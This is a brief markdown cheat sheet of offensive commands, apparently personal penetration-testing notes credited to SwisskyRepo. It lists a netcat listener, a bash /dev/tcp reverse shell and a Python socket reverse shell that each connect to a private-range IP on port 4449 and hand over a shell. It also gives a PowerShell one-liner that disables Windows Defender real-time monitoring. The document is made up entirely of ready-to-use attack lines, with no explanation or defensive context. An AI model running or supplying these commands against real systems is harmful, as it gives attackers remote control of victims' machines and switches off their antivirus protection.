## Reverse Shells
* `nc -nlvp (port #)`
* `/bin/bash -i >& /dev/tcp/10.0.17.36/4449 0>&1`
### Disable Windows Defender
* `Set-MpPreference -DisableRealtimeMonitoring $true`
### Python Reverse Shell
* `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.121",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'`
* Credits to SwisskyRepo